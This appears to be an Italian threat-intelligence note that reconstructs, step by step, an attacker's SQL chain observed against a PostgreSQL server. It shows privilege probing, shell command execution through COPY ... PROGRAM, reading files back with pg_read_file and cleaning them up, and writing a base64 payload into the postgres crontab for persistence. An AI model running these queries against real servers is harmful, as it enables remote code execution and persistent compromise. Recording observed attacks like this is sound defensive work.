# Catena SQL, in ordine

Query osservate. `<SENSOR>` è oscurato, `<T>` è un contatore in millisecondi generato dall'attaccante.

## A. Preparazione
```sql
SET statement_timeout=180000;
SELECT version();
```

## B. Quali primitive sono disponibili
```sql
SELECT current_setting('is_superuser');
SELECT pg_has_role(current_user, 'pg_execute_server_program', 'MEMBER');
SELECT has_function_privilege(current_user, 'pg_read_file(text)', 'EXECUTE');
SELECT lo_from_bytea(0, decode('cHJvYmU=', 'base64'));          -- "probe": large object
CREATE TEMP TABLE _capf(t text); COPY (SELECT 'probe') TO '/tmp/_cap.f';
```

## C. Esecuzione comandi, due metodi in parallelo
```sql
-- 1) output in tabella temporanea
DROP TABLE IF EXISTS _mc;
CREATE TEMP TABLE _mc(x text);
COPY _mc FROM PROGRAM '{ uname -m ; } 2>&1 | tr -d ''\r'' | tr ''\n'' '' '' | tr ''\t'' '' '' | tr -d ''\000''';
SELECT x FROM _mc;

-- 2) output su file, riletto con pg_read_file e cancellato
COPY (SELECT 1) TO PROGRAM '{ uname -m ; } > /tmp/_sh_pg<SENSOR>_<T>_6334 2>&1';
SELECT pg_read_file('/tmp/_sh_pg<SENSOR>_<T>_6334');
COPY (SELECT 1) TO PROGRAM 'rm -f /tmp/_sh_pg<SENSOR>_<T>_6334';
```

## D. Scrittura dei file (config, script, crontab)
```sql
DROP TABLE IF EXISTS _wf;
CREATE TEMP TABLE _wf(t text);
INSERT INTO _wf VALUES ('<base64>');
COPY (SELECT t FROM _wf) TO PROGRAM 'base64 -d > /var/spool/cron/crontabs/postgres';
```
Per config e script la query registrata si interrompe dentro il base64, quindi il percorso di destinazione non è visibile.
